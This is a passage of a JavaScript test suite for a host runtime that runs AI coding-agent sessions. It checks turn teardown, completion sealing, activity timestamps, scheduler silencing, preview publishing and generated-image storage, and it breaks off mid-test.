for (const [path, steps] of [
  ['session invalidation', session => ({ beforeDispose: () => failRunningTurn(session) })],
  ['shutdown', session => ({ beforeDispose: () => failRunningTurn(session) })],
  ['logout', session => ({ beforeDispose: () => failRunningTurn(session), afterDispose: async () => ({ signedOut: true }) })],
]) {
  test(`owner boundary, ${path}: a turn that ends on the teardown before dispose writes no end and is interrupted at the next start`, async t => {
    const b = await boundaryTask(t, `boundary-teardown-${path.replace(/\W+/g, '-')}`);
    const session = await b.startTurn();
    const { errors } = await runOwnerBoundary(b.boundary, { ...steps(session), dispose: () => b.h.queue.dispose() });
    assert.deepEqual(errors, []);
    assert.deepEqual(b.ended, [], 'the executor marks no end once the boundary began');
    assert.equal((await b.markers()).endedAt, null);
    assert.equal(await b.interruptedAtNextStart(), true);
  });
}

test('owner boundary: no input is accepted once it began, and the shared turn-end suppression holds until the teardown ends', async t => {
  const b = await boundaryTask(t, 'boundary-suppression');
  await b.startTurn();
  let suppressedEnd;
  const { errors } = await runOwnerBoundary(b.boundary, {
    beforeDispose: async () => {
      await assert.rejects(b.h.queue.enqueue('boundary-suppression', { clientId: 'late', text: 'after the boundary' }), /session is closed/);
      markSessionTurnEnded('boundary-suppression');
      await drainSessionActiveTurnWrites('boundary-suppression');
      suppressedEnd = (await b.markers()).endedAt;
    },
    dispose: () => b.h.queue.dispose(),
  });
  assert.deepEqual(errors, []);
  assert.equal(suppressedEnd, null);
  markSessionTurnEnded('boundary-suppression');
  await drainSessionActiveTurnWrites('boundary-suppression');
  assert.equal(typeof (await b.markers()).endedAt, 'number');
});

async function boundaryChat(b, sessionId, clientId) {
  const writes = [];
  const response = Object.assign(new EventEmitter(), { writableEnded: false, headersSent: false, destroyed: false,
    writeHead() { this.headersSent = true; }, write(chunk) { writes.push(String(chunk)); },
    end(chunk) { if (chunk) writes.push(String(chunk)); this.writableEnded = true; this.emit('close'); } });
  const chat = createChatHandler({ events: b.hub, readSession: async id => ({ id, status: 'active' }),
    enqueue: (id, input) => b.h.queue.enqueue(id, input), inputStatus: (id, input) => b.h.queue.inputStatus(id, input),
    onBoundaryStop: b.boundary.onStop });
  await chat(Readable.from([Buffer.from(JSON.stringify({ sessionId, clientId, prompt: 'via chat' }))]), response);
  await waitFor(() => b.h.maker.sessions.get(sessionId)?.sent.length === 1);
  const events = () => writes.filter(chunk => chunk.startsWith('data: ')).map(chunk => JSON.parse(chunk.slice(6)));
  return { response, events };
}

test('owner boundary, /chat: the stream ends with the interrupted receipt when the boundary begins, the same receipt a stopped turn gets', async t => {
  const b = await boundaryTask(t, 'boundary-chat');
  const stopped = await boundaryChat(b, 'boundary-chat', 'chat-stopped');
  await b.h.queue.stop('boundary-chat');
  await waitFor(() => stopped.response.writableEnded);
  const stoppedReceipt = stopped.events().at(-1);

  const running = await boundaryChat(b, 'boundary-chat-2', 'chat-boundary');
  const teardown = runOwnerBoundary(b.boundary, { dispose: () => b.h.queue.dispose() });
  assert.equal(running.response.writableEnded, true);
  await teardown;
  const boundaryReceipt = running.events().at(-1);
  const { seq, ...stoppedFields } = stoppedReceipt;
  assert.equal(typeof seq, 'number', 'the stopped turn\'s receipt went through the event hub');
  assert.deepEqual(stoppedFields, { type: 'input_receipt', sessionId: 'boundary-chat', inputClientId: 'chat-stopped',
    clientId: 'chat-stopped', status: 'interrupted' });
  assert.deepEqual(boundaryReceipt, { type: 'input_receipt', sessionId: 'boundary-chat-2', inputClientId: 'chat-boundary',
    clientId: 'chat-boundary', status: 'interrupted' });
});

test('turn seal: the Host seals the last reply of a turn as the desktop does', { timeout: 30_000 }, async t => {
  const db = await recoveryDatabase(t);
  const { h } = assembledRuntime(t, db);
  const anchor = { agentKind: 'codex', sdkSessionId: 'thread-1', kind: 'turn', id: 'turn-1' };
  const cases = [
    { id: 'seal-done', terminal: { type: 'done', data: {}, agentMeta: { nativeForkAnchor: anchor } },
      meta: { turnCompleted: true, nativeForkAnchor: anchor } },
    { id: 'seal-codex-done', terminal: { type: 'done', source: 'codex', data: { raw: { id: 'turn-2', status: 'completed' } },
      agentMeta: { nativeForkAnchor: anchor } }, meta: { turnCompleted: true, nativeForkAnchor: anchor } },
    { id: 'seal-codex-stopped', terminal: { type: 'done', source: 'codex', data: { raw: { id: 'turn-3', status: 'interrupted' } },
      agentMeta: { nativeForkAnchor: anchor } }, meta: { turnCompleted: false, nativeForkAnchor: anchor } },
    { id: 'seal-error', terminal: { type: 'error', data: { message: 'provider failed', isTerminal: true } },
      meta: { turnCompleted: false } },
  ];
  for (const { id, terminal, meta } of cases) {
    await db.createTask(id);
    await h.queue.enqueue(id, { clientId: `${id}-input`, text: 'work' });
    await waitFor(() => h.maker.sessions.get(id)?.sent.length === 1);
    const session = h.maker.sessions.get(id);
    const stamp = { sessionTurnGeneration: session.generation, sessionInstanceId: session.instanceId };
    session.emit({ type: 'text', data: { text: `reply of ${id}` }, ...stamp });
    session.emit({ ...terminal, ...stamp });
    await waitFor(() => !h.queue.projection(id).turnInProgress);
    const [row] = db.db.prepare("SELECT agent_meta FROM messages WHERE session_id = ? AND role = 'assistant'").all(id);
    const agentMeta = JSON.parse(row.agent_meta ?? '{}');
    assert.deepEqual({ turnCompleted: agentMeta.turnCompleted, ...(agentMeta.nativeForkAnchor ? { nativeForkAnchor: agentMeta.nativeForkAnchor } : {}) },
      meta, id);
  }
});

for (const [source, status] of [['pi', 'cancelled'], ['claude-code', 'cancelled'], ['claude-code', 'completed']]) {
  test(`turn seal: a ${status} ${source} done records the correct completion`, { timeout: 30_000 }, async t => {
    t = lifoCleanup(t);
    const db = await recoveryDatabase(t);
    const id = 'seal-reply';
    await db.createTask(id);
    if (source === 'pi') db.db.prepare("UPDATE sessions SET agent_kind = 'pi' WHERE id = ?").run(id);
    const { h } = assembledRuntime(t, db, {
      readSession: async id => ({ id, status: 'active', agentKind: source, model: 'stored-model',
        workingDir: db.root, providerId: 'xd', permissionMode: 'ask', planModeEnabled: false }),
    });
    await h.queue.enqueue(id, { clientId: 'seal-input', text: 'work' });
    await waitFor(() => h.maker.getSession(id)?.sent.length === 1);
    const session = h.maker.getSession(id);
    const stamp = { sessionTurnGeneration: session.generation, sessionInstanceId: session.instanceId };
    session.emit({ type: 'text', source, data: { text: 'reply so far' }, ...stamp });
    session.emit({ type: 'done', source, data: { status }, ...stamp });
    await waitFor(() => !h.queue.projection(id).turnInProgress);

    const [reply] = db.db.prepare("SELECT agent_meta FROM messages WHERE session_id = ? AND role = 'assistant'").all(id);
    const meta = JSON.parse(reply.agent_meta);
    assert.equal(meta.turnCompleted, status === 'completed');
    assert.equal(meta.nativeForkAnchor, undefined);
    assert.deepEqual(db.errorRows(id), [], 'a cancelled done adds no error row');
  });
}

test('turn seal: continuation boundaries and background turns are sealed as the desktop seals them', { timeout: 30_000 }, async t => {
  const db = await recoveryDatabase(t);
  const { h } = assembledRuntime(t, db);
  await db.createTask('seal-continued');
  await h.queue.enqueue('seal-continued', { clientId: 'seal-continued-input', text: 'work' });
  await waitFor(() => h.maker.sessions.get('seal-continued')?.sent.length === 1);
  const session = h.maker.sessions.get('seal-continued');
  const stamp = { sessionTurnGeneration: session.generation, sessionInstanceId: session.instanceId };
  const replies = () => db.db.prepare("SELECT content, agent_meta FROM messages WHERE session_id = ? AND role = 'assistant' ORDER BY rowid")
    .all('seal-continued').map(row => ({ text: row.content, turnCompleted: JSON.parse(row.agent_meta ?? '{}').turnCompleted }));
  session.emit({ type: 'text', data: { text: 'first segment' }, ...stamp });
  session.emit({ type: 'done', data: {}, turnContinuationId: 0, ...stamp });
  await waitFor(() => replies().length === 1 && replies()[0].turnCompleted === true);
  session.emit({ type: 'text', data: { text: 'second segment' }, ...stamp });
  session.emit({ type: 'done', data: {}, ...stamp });
  await waitFor(() => !h.queue.projection('seal-continued').turnInProgress);
  session.emit({ type: 'text', data: { text: 'background reply' }, turnScope: 'background' });
  session.emit({ type: 'done', data: {}, turnScope: 'background' });
  await waitFor(() => replies().length === 3 && replies()[2].turnCompleted !== undefined);
  assert.deepEqual(replies(), [
    { text: 'first segment', turnCompleted: true },
    { text: 'second segment', turnCompleted: true },
    { text: 'background reply', turnCompleted: true },
  ]);
});

test('list activity: a dispatched or steered input moves the task\'s activity time forward, as the desktop does', { timeout: 30_000 }, async t => {
  const db = await recoveryDatabase(t);
  const { createHostSessionActivity } = await import('./session-activity.ts');
  const events = [];
  const write = createHostSessionActivity({ getOwner: getCurrentDbClientSnapshot, publish: event => events.push(event) });
  const calls = [];
  const { h } = assembledRuntime(t, db, {
    touchSessionActivity: async (id, atMs) => { calls.push({ id, atMs }); await write(id, atMs); },
  });
  const activity = id => db.db.prepare('SELECT last_activity_at FROM sessions WHERE id = ?').get(id).last_activity_at;
  await db.createTask('activity');
  const beforeDispatch = Date.now();
  await h.queue.enqueue('activity', { clientId: 'activity-input', text: 'work' });
  await waitFor(() => h.maker.sessions.get('activity')?.sent.length === 1);
  await waitFor(() => calls.length === 1);
  assert.equal(calls[0].id, 'activity');
  assert.ok(calls[0].atMs >= beforeDispatch - 1 && calls[0].atMs <= Date.now(), 'the time before the vendor call');
  await waitFor(() => activity('activity') >= calls[0].atMs);
  db.db.prepare('UPDATE sessions SET last_activity_at = 1, updated_at = 1 WHERE id = ?').run('activity');
  const session = h.maker.sessions.get('activity');
  session.steer = async () => {};
  await h.queue.steer('activity', { clientId: 'activity-steer', text: 'continue' });
  await waitFor(() => calls.length === 2 && activity('activity') > 1);
  assert.equal(calls[1].atMs, undefined, 'a steer writes the current time');
  const row = db.db.prepare('SELECT last_activity_at, updated_at FROM sessions WHERE id = ?').get('activity');
  assert.deepEqual(events.at(-1), { type: 'session_changed', sessionId: 'activity',
    patch: { lastActivityAt: new Date(row.last_activity_at).toISOString(), updatedAt: new Date(row.updated_at).toISOString() } });
});

test('list activity: a first user turn silenced after dispatch has no previous delivery', async t => {
  const db = await recoveryDatabase(t);
  const { createHostTouchUserSend } = await import('./touch-user-send.ts');
  const { createHostSessionActivity } = await import('./session-activity.ts');
  const { taskInboxSection } = await import('@cindy/maker-shared/live-task-priority');
  const ports = { getOwner: getCurrentDbClientSnapshot, publish() {}, broadcastRecentWorkdirsChanged() {} };
  const send = createHostTouchUserSend(ports);
  const sent = Date.now() - 5000;
  const id = 'silent-first-input';
  await db.createTask(id);
  let lastTurnInboxPolicy;
  const { h } = assembledRuntime(t, db, {
    touchUserSend: sessionId => send(sessionId, sent),
    touchSessionActivity: createHostSessionActivity(ports),
    recordTurnInboxPolicy: (_, policy) => { lastTurnInboxPolicy = policy; },
  });
  await enqueue(h, id, { clientId: 'first', text: 'work' });
  await settle();
  const session = h.maker.getSession(id);
  session.emit({ type: 'status', data: { isRunning: true } });
  assert.equal(h.queue.setCurrentTurnNotification(id, 'silent').ok, true);
  session.emit({ type: 'done', data: { result: 'quiet' } });
  await waitFor(() => lastTurnInboxPolicy === 'silent' && !h.queue.projection(id).turnInProgress);
  const row = db.db.prepare('SELECT user_send_at, last_activity_at, inbox_handled_at FROM sessions WHERE id = ?').get(id);
  assert.equal(row.user_send_at, sent);
  const task = { userSendAt: new Date(row.user_send_at).toISOString(), lastActivityAt: new Date(row.last_activity_at).toISOString(),
    inboxHandledAt: row.inbox_handled_at, lastTurnInboxPolicy };
  assert.equal(taskInboxSection(task, { waiting: false, running: false }, Date.now()), null);
  assert.equal(row.last_activity_at, sent);
});

test('a silent group final stays out of the task history and list activity', async t => {
  const { beginScheduledGroupOutput } = await import('../../../desktop/src/main/scheduler-host/silent-output.ts');
  const db = await recoveryDatabase(t);
  const { createHostSessionActivity } = await import('./session-activity.ts');
  const write = createHostSessionActivity({ getOwner: getCurrentDbClientSnapshot, publish: () => {} });
  const { h } = assembledRuntime(t, db, { touchSessionActivity: write });
  const sessionId = 'group-check';
  await db.createTask(sessionId);
  db.db.prepare('UPDATE sessions SET last_activity_at = 1000 WHERE id = ?').run(sessionId);
  const turnOrigin = { kind: 'scheduler', scheduleId: 'check', scheduleName: 'Check', runId: 'quiet' };
  t.after(beginScheduledGroupOutput(turnOrigin.scheduleId, turnOrigin.runId));
  await h.queue.schedulerQueue().enqueuePrompt({
    sessionId, text: 'check', persistedContent: 'check', origin: turnOrigin, onAccepted: () => {},
  });
  await waitFor(() => h.maker.sessions.get(sessionId)?.sent.length === 1);
  const session = h.maker.sessions.get(sessionId);
  session.emit({ type: 'status', data: { isRunning: true }, turnOrigin });
  session.emit({ type: 'text', data: { text: 'NO_REPLY', isFinal: true }, turnOrigin });
  session.emit({ type: 'status', data: { isRunning: false }, turnOrigin });
  session.emit({ type: 'done', data: { result: 'NO_REPLY' }, turnOrigin });
  await waitFor(() => !h.queue.isTurnRunning(sessionId));
  await new Promise(resolve => setImmediate(resolve));
  assert.equal(db.db.prepare('SELECT last_activity_at FROM sessions WHERE id = ?').get(sessionId).last_activity_at, 1000);
  assert.deepEqual(db.db.prepare("SELECT content FROM messages WHERE session_id = ? AND role = 'assistant'").all(sessionId), []);
});

test('list activity: a silenced scheduler turn leaves last_activity_at unchanged while notified and failed turns advance it', { timeout: 30_000 }, async t => {
  const { setSilencedRunProbe } = await import('../../../desktop/src/main/scheduler-host/silent-output.ts');
  const silencedRuns = new Set(['run-silent']);
  setSilencedRunProbe(runId => silencedRuns.has(runId));
  t.after(() => setSilencedRunProbe(null));

  const db = await recoveryDatabase(t);
  const { createHostSessionActivity } = await import('./session-activity.ts');
  const write = createHostSessionActivity({ getOwner: getCurrentDbClientSnapshot, publish: () => {} });
  const { h } = assembledRuntime(t, db, { touchSessionActivity: write });
  const activity = id => db.db.prepare('SELECT last_activity_at FROM sessions WHERE id = ?').get(id).last_activity_at;
  await db.createTask('silent-sch');
  db.db.prepare('UPDATE sessions SET last_activity_at = 1000, updated_at = 1000 WHERE id = ?').run('silent-sch');

  const sq = h.queue.schedulerQueue();
  const silentOrigin = { kind: 'scheduler', scheduleId: 'sch-1', scheduleName: 'PR #1', runId: 'run-silent' };
  await sq.enqueuePrompt({
    sessionId: 'silent-sch',
    text: 'check',
    persistedContent: 'check',
    origin: silentOrigin,
    onAccepted: () => {},
  });
  await waitFor(() => h.maker.sessions.get('silent-sch')?.sent.length === 1);
  const session = h.maker.sessions.get('silent-sch');
  session.emit({ type: 'status', data: { isRunning: true }, turnOrigin: silentOrigin });
  session.emit({ type: 'status', data: { isRunning: false }, turnOrigin: silentOrigin });
  session.emit({ type: 'done', data: { result: 'ok' }, turnOrigin: silentOrigin });
  await waitFor(() => !h.queue.isTurnRunning('silent-sch'));
  await new Promise(resolve => setImmediate(resolve));
  assert.equal(activity('silent-sch'), 1000, 'pre-silenced scheduler turn must not advance last_activity_at');

  const midSilentOrigin = { kind: 'scheduler', scheduleId: 'sch-1', scheduleName: 'PR #1', runId: 'run-mid-silent' };
  await sq.enqueuePrompt({
    sessionId: 'silent-sch',
    text: 'check-mid',
    persistedContent: 'check-mid',
    origin: midSilentOrigin,
    onAccepted: () => {},
  });
  await waitFor(() => session.sent.length === 2);
  session.emit({ type: 'status', data: { isRunning: true }, turnOrigin: midSilentOrigin });
  silencedRuns.add('run-mid-silent');
  session.emit({ type: 'status', data: { isRunning: false }, turnOrigin: midSilentOrigin });
  session.emit({ type: 'done', data: { result: 'quiet' }, turnOrigin: midSilentOrigin });
  await waitFor(() => !h.queue.isTurnRunning('silent-sch'));
  await new Promise(resolve => setImmediate(resolve));
  assert.equal(activity('silent-sch'), 1000, 'mid-turn silenced scheduler turn must not advance last_activity_at');

  const notifyOrigin = { kind: 'scheduler', scheduleId: 'sch-1', scheduleName: 'PR #1', runId: 'run-notify' };
  await sq.enqueuePrompt({
    sessionId: 'silent-sch',
    text: 'alert',
    persistedContent: 'alert',
    origin: notifyOrigin,
    onAccepted: () => {},
  });
  await waitFor(() => session.sent.length === 3);
  session.emit({ type: 'status', data: { isRunning: true }, turnOrigin: notifyOrigin });
  session.emit({ type: 'done', data: { result: 'needs user' }, turnOrigin: notifyOrigin });
  await waitFor(() => !h.queue.isTurnRunning('silent-sch'));
  await waitFor(() => activity('silent-sch') > 1000);

  db.db.prepare('UPDATE sessions SET last_activity_at = 2000, updated_at = 2000 WHERE id = ?').run('silent-sch');
  await sq.enqueuePrompt({
    sessionId: 'silent-sch',
    text: 'fail',
    persistedContent: 'fail',
    origin: silentOrigin,
    onAccepted: () => {},
  });
  await waitFor(() => session.sent.length === 4);
  session.emit({ type: 'status', data: { isRunning: true }, turnOrigin: silentOrigin });
  session.emit({ type: 'error', data: { message: 'boom', isTerminal: true }, turnOrigin: silentOrigin });
  await waitFor(() => activity('silent-sch') > 2000);
});

test('list preview: after a done the Host publishes the latest visible message as the task\'s preview', { timeout: 30_000 }, async t => {
  const db = await recoveryDatabase(t);
  const { h } = assembledRuntime(t, db);
  const { latestVisiblePreview } = await import('../../../desktop/src/main/localDb/latestMessageText.ts');
  const previews = id => h.events.filter(event => event.type === 'session_changed' && event.sessionId === id
    && event.patch && 'preview' in event.patch).map(event => event.patch.preview);
  for (const [id, terminal] of [['preview-done', { type: 'done', data: {} }],
    ['preview-error', { type: 'error', data: { message: 'provider failed', isTerminal: true } }]]) {
    await db.createTask(id);
    await h.queue.enqueue(id, { clientId: `${id}-input`, text: 'work' });
    await waitFor(() => h.maker.sessions.get(id)?.sent.length === 1);
    const session = h.maker.sessions.get(id);
    const stamp = { sessionTurnGeneration: session.generation, sessionInstanceId: session.instanceId };
    session.emit({ type: 'text', data: { text: `final words of ${id}` }, ...stamp });
    session.emit({ ...terminal, ...stamp });
    await waitFor(() => !h.queue.projection(id).turnInProgress);
  }
  await waitFor(() => previews('preview-done').length > 0);
  assert.deepEqual(previews('preview-done'), [await latestVisiblePreview('preview-done')]);
  assert.match(previews('preview-done')[0], /final words of preview-done/);
  assert.deepEqual(previews('preview-error'), [], 'a terminal error refreshes no preview');
  const session = h.maker.sessions.get('preview-done');
  session.emit({ type: 'text', data: { text: 'background words' }, turnScope: 'background' });
  session.emit({ type: 'done', data: {}, turnScope: 'background' });
  await waitFor(() => previews('preview-done').length === 2);
  assert.match(previews('preview-done')[1], /background words/);
  assert.deepEqual(previews('preview-done')[1], await latestVisiblePreview('preview-done'));
});

const PNG_1X1 = 'iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNkYPhfDwAChwGA60e6kgAAAABJRU5ErkJggg==';
async function generatedImageFixture(t, id) {
  t = lifoCleanup(t);
  const db = await recoveryDatabase(t);
  const published = [];
  const hub = { publish: event => published.push(event) };
  const persistMessage = createHostMessageStore({ getOwner: getCurrentDbClientSnapshot, publish: event => hub.publish(event) });
  let resumeImageRecovery;
  const images = createHostGeneratedImages({ createMessage: persistMessage, publish: event => hub.publish(event),
    isProfileHeld: () => h.queue.isHeldForDesktop(),
    registerProfileRelease: resumeRecovery => { resumeImageRecovery = resumeRecovery; } });
  const h = createHarness({ hub, persistMessage, getOwner: getCurrentDbClientSnapshot,
    deliverCodexGeneratedImage: images.deliverCodexGeneratedImage,
    readSession: async sid => ({ id: sid, status: 'active', agentKind: 'codex', model: 'm', workingDir: db.root,
      providerId: 'xd', permissionMode: 'ask', planModeEnabled: false }) });
  t.after(() => h.queue.dispose());
  const refs = () => db.db.prepare('SELECT hash, ref_kind, ref_id FROM media_refs ORDER BY ref_id').all();
  const openTask = async taskId => {
    await db.createTask(taskId);
    await enqueue(h, taskId, { clientId: `${taskId}-input`, text: 'draw it' });
    const session = h.maker.getSession(taskId);
    const holds = [];
    session.holdEventStream = followUps => { holds.push(followUps); return true; };
    const emitImage = data => session.emit({ type: 'image', source: 'codex', sessionTurnGeneration: session.generation,
      sessionInstanceId: session.instanceId, data: { kind: 'generation', blockId: 'block-1', threadId: 'thread-1',
        turnId: 'turn-1', status: 'completed', ...data } });
    const rows = () => db.db.prepare('SELECT client_id, role, content FROM messages WHERE session_id = ? AND role IN (?, ?) ORDER BY created_at')
      .all(taskId, 'tool_use', 'tool_result');
    const endTurn = async () => {
      session.emit({ type: 'done', data: {}, sessionTurnGeneration: session.generation, sessionInstanceId: session.instanceId });
      await waitFor(() => published.some(event => event.type === 'done' && event.sessionId === taskId));
    };
    return { session, holds, emitImage, rows, endTurn };
  };
  const first = await openTask(id);
  return { ...first, db, h, resumeImageRecovery, published, refs, openTask };
}
const resultOf = row => JSON.parse(JSON.parse(row.content));

test('a Codex generated image is stored, saved as its imagegen rows with a media reference, and published by address, never as base64', { timeout: 30_000 }, async t => {
  const f = await generatedImageFixture(t, 'image-stored');
  f.emitImage({ data: PNG_1X1 });
  assert.equal(f.holds.length, 1, 'the stream waits for the delivery');
  const followUps = await f.holds[0];
  assert.deepEqual(followUps.map(event => event.type), ['tool_use', 'tool_result_full', 'tool_result']);
  const [use, result] = f.rows();
  assert.equal(use.role, 'tool_use');
  const content = resultOf(result);
  assert.equal(content.native_image_delivery.state, 'stored');
  const hash = createHash('sha256').update(Buffer.from(PNG_1X1, 'base64')).digest('hex');
  assert.equal(content.xdt_image_url, `cindy-media://blobs/${hash}.png`);
  assert.ok(existsSync(hostBlobStore.resolveSafe(content.xdt_image_url).absPath), 'the bytes are in the media store');
  await waitFor(() => f.refs().length === 1);
  assert.deepEqual(f.refs(), [{ hash, ref_kind: 'session-attachment', ref_id: 'image-stored' }]);
  const wire = JSON.stringify(f.published);
  assert.equal(wire.includes(PNG_1X1), false, 'no published event carries the bytes');
  assert.equal(f.published.some(event => event.type === 'image'), false);
  assert.ok(f.published.some(event => event.type === 'tool_result_full' && event.persistId === result.client_id
    && event.resolvedContent.includes(content.xdt_image_url)));
  assert.equal(f.published.filter(event => event.type === 'message_created' && event.message.clientId === result.client_id
    && JSON.stringify(event.message.content).includes(content.xdt_image_url)).length, 2);
});

test('a Codex generated image that cannot be stored, arriving after its turn ended, is saved and published as a failed delivery, never as base64', { timeout: 30_000 }, async t => {
  bindHostUiText(() => ['en']);
  t.after(() => configureUiText((_key, fallback) => fallback));
  const f = await generatedImageFixture(t, 'image-failed');
  const notAnImage = Buffer.from('these bytes are not an image').toString('base64');
  await f.endTurn();
  f.emitImage({ data: notAnImage });
  assert.deepEqual((await f.holds[0]).map(event => event.type), ['tool_use', 'tool_result_full', 'tool_result']);
  const content = resultOf(f.rows()[1]);
  assert.deepEqual(content.native_image_delivery, { id: content.native_image_delivery.id, state: 'failed', errorCode: 'INVALID_IMAGE' });
  assert.equal(content.ok, false);
  assert.equal(content.text, 'Image delivery failed. Retry transferring the existing image.');
  assert.deepEqual(f.refs(), []);
  assert.equal(JSON.stringify(f.published).includes(notAnImage), false, 'no published event carries the bytes');
  assert.equal(f.published.some(event => event.type === 'image'), false);
});

async function preparationFixture(t, id, { getOwner = getCurrentDbClientSnapshot } = {}) {
  t = lifoCleanup(t);
  const db = await recoveryDatabase(t);
  const published = [];
  const hub = { publish: event => published.push(event) };
  const interactions = createInteractionBroker({ hub });
  const persistMessage = createHostMessageStore({ getOwner: getCurrentDbClientSnapshot, publish: event => hub.publish(event) });
  const h = createHarness({ hub, persistMessage, getOwner, interactions,
    readSession: async sid => ({ id: sid, status: 'active', agentKind: 'claude-code', model: 'm', workingDir: db.root,
      providerId: 'xd', permissionMode: 'ask', planModeEnabled: false }) });
  const create = h.maker.createSession.bind(h.maker);
  h.maker.createSession = async opts => {
    const session = await create(opts);
    session.setInteractionListener = listener => { session.interactionListener = listener; };
    const recoveryListeners = new Set();
    session.onRuntimeRecovery = listener => { recoveryListeners.add(listener); return () => recoveryListeners.delete(listener); };
    session.emitRuntimeRecovery = event => { for (const listener of [...recoveryListeners]) listener(event); };
    return session;
  };
  t.after(() => { interactions.dispose(); return h.queue.dispose(); });
  await db.createTask(id);
  await enqueue(h, id, { clientId: `${id}-input`, text: 'go' });
  const session = h.maker.getSession(id);
  const turnEvent = event => session.emit({ ...event, sessionTurnGeneration: session.generation, sessionInstanceId: session.instanceId });
  const endTurn = async () => {
    turnEvent({ type: 'done', data: {} });
    await waitFor(() => published.some(event => event.type === 'done'));
  };
  const rows = role => db.db.prepare('SELECT content FROM messages WHERE session_id = ? AND role = ?').all(id, role)
    .map(row => { try { return JSON.parse(row.content); } catch { return row.content; } });
  return { db, h, published, interactions, session, turnEvent, endTurn, rows };
}

test('a question the runtime withdraws after its turn ended leaves the pending cards, and its withdrawal is saved', { timeout: 30_000 }, async t => {
  const f = await preparationFixture(t, 'withdrawn');
  const answer = f.session.interactionListener({ requestId: 'question-1', kind: 'ask_user_question',
    questions: [{ question: 'Which one?', options: [] }] }, new AbortController().signal);
  await waitFor(() => f.interactions.pending('withdrawn').length === 1 && f.rows('ask_user').length === 1);
  await f.endTurn();
  f.session.emit({ type: 'interaction_dismissed', data: { requestId: 'question-1', reason: 'question_withdrawn',
    withdrawalReason: 'answered in the conversation' } });
  await waitFor(() => f.interactions.pending('withdrawn').length === 0);
  assert.deepEqual(await answer, { kind: 'ask_user_question', answers: {}, dismissed: true });
  await waitFor(() => f.rows('ask_user')[0]?.status === 'cancelled');
  assert.equal(f.rows('ask_user')[0].withdrawalReason, 'answered in the conversation');
  assert.deepEqual(f.published.filter(event => event.type === 'interaction_dismissed'), [{ type: 'interaction_dismissed',
    sessionId: 'withdrawn', requestId: 'question-1', reason: 'question_withdrawn', withdrawalReason: 'answered in the conversation' }]);
});

test('a standalone notice is its own row in and out of a turn, never reply text or a client text event', { timeout: 30_000 }, async t => {
  const f = await preparationFixture(t, 'notices');
  f.turnEvent({ type: 'text', standaloneText: true, data: { text: 'Extension ready' } });
  f.turnEvent({ type: 'text', data: { text: 'The reply', isFinal: true }, agentMeta: { uuid: 'reply-1' } });
  await f.endTurn();
  f.session.emit({ type: 'text', standaloneText: true, data: { text: 'Extension stopped' } });
  await waitFor(() => f.rows('assistant').length === 3);
  assert.deepEqual(f.rows('assistant').sort(), ['Extension ready', 'Extension stopped', 'The reply']);
  assert.equal(f.published.some(event => event.type === 'text' && /Extension/.test(event.data?.text ?? '')), false);
});

test('a Claude Opus plan-mode terminal error carries its normalized reason and consumes the observation', { timeout: 30_000 }, async t => {
  const f = await preparationFixture(t, 'opus-plan');
  recordClaudeRequestRoute(91, 'opus-plan', 'gateway');
  const sink = createClaudeGatewayErrorObserver()({ reqId: 91, method: 'POST', url: '/v1/messages',
    upstreamBase: 'https://gateway.example.com', status: 400, requestHeaders: {}, responseHeaders: {},
    requestBody: Buffer.from(JSON.stringify({ model: 'claude-opus-5' })) });
  sink.onData(Buffer.from(JSON.stringify({ type: 'error', error: { type: 'invalid_request',
    message: 'Claude Opus is not available with the Claude Pro plan.' } })));
  sink.onEnd();
  f.turnEvent({ type: 'error', data: { message: 'Claude Opus is not available with the Claude Pro plan.' } });
  await waitFor(() => f.published.some(event => event.type === 'error'));
  assert.equal(f.published.find(event => event.type === 'error').data.reason, CLAUDE_GATEWAY_OPUS_PLAN_MISMATCH_REASON);
  assert.equal(consumeClaudeOpusPlanMismatch('opus-plan'), null, 'the observation was consumed');
  await waitFor(() => f.db.errorRows('opus-plan').length === 1);
});
const turnEndWrites = calls => calls.filter(call => call.skipActiveGoal === true);
const activitySpy = () => {
  const calls = [];
  return { calls, touchSessionActivity: async (id, atMs, skipActiveGoal) => { calls.push({ id, atMs, skipActiveGoal }); } };
};

test('list activity: a turn\'s done writes the task\'s activity time at its end, once', async t => {
  const spy = activitySpy();
  const h = createHarness({ touchSessionActivity: spy.touchSessionActivity });
  t.after(() => h.queue.dispose());
  await enqueue(h, 'turn-end', { clientId: 'turn-end-input', text: 'work' });
  const session = h.maker.getSession('turn-end');
  session.emit({ type: 'status', data: { isRunning: true } });
  session.emit({ type: 'text', data: { text: 'answer', isFinal: true } });
  const before = Date.now();
  session.emit({ type: 'done', data: {} });
  const after = Date.now();
  await waitFor(() => !h.queue.projection('turn-end').turnInProgress);
  session.emit({ type: 'status', data: { isRunning: false } });
  await settle();
  assert.equal(turnEndWrites(spy.calls).length, 1, 'a done and its idle status write once');
  assert.ok(turnEndWrites(spy.calls)[0].atMs >= before && turnEndWrites(spy.calls)[0].atMs <= after);
});

test('list activity: a turn an automatic resume holds writes its end time only when the resume gives up, with one error row', async t => {
  const spy = activitySpy();
  const r = await resumeHarness(t, { touchSessionActivity: spy.touchSessionActivity });
  r.session.emit({ type: 'status', data: { isRunning: true } });
  const before = Date.now();
  await r.interrupt();
  const after = Date.now();
  assert.deepEqual(turnEndWrites(spy.calls), [], 'held while the resume owns the turn');
  assert.deepEqual(r.errorRows(), []);
  r.session.send = async () => { throw new Error('vendor failed'); };
  for (let i = 0; i < 100 && !r.response.writableEnded; i += 1) { t.mock.timers.tick(500); await settle(); }
  assert.equal(r.response.writableEnded, true);
  await settle();
  assert.equal(turnEndWrites(spy.calls).length, 1, 'committed once by the give-up');
  assert.ok(turnEndWrites(spy.calls)[0].atMs >= before && turnEndWrites(spy.calls)[0].atMs <= after, 'at the turn\'s own end');
  assert.equal(r.errorRows().length, 1, 'the held error row exactly once');
  t.mock.timers.reset();
  await r.h.queue.dispose();
  assert.equal(r.errorRows().length, 1);
  assert.equal(turnEndWrites(spy.calls).length, 1);
});

test('failed turn tail: the done after a held terminal error does not complete the failed turn', async t => {
  const spy = activitySpy();
  const r = await resumeHarness(t, { touchSessionActivity: spy.touchSessionActivity });
  r.session.emit({ type: 'status', data: { isRunning: true } });
  const before = Date.now();
  await r.interrupt();
  const after = Date.now();
  const streamedBefore = r.streamed().length;
  const token = r.session.sendOptions.at(-1)?.turnAttemptToken;
  r.session.emit({ type: 'done', data: {}, ...(typeof token === 'number' ? { turnAttemptToken: token } : {}) });
  await settle();
  assert.equal(r.response.writableEnded, false, 'the stream still follows the resume');
  assert.equal(r.streamed().slice(streamedBefore).some(event => event.type === 'done'), false, 'the paired done reaches no client');
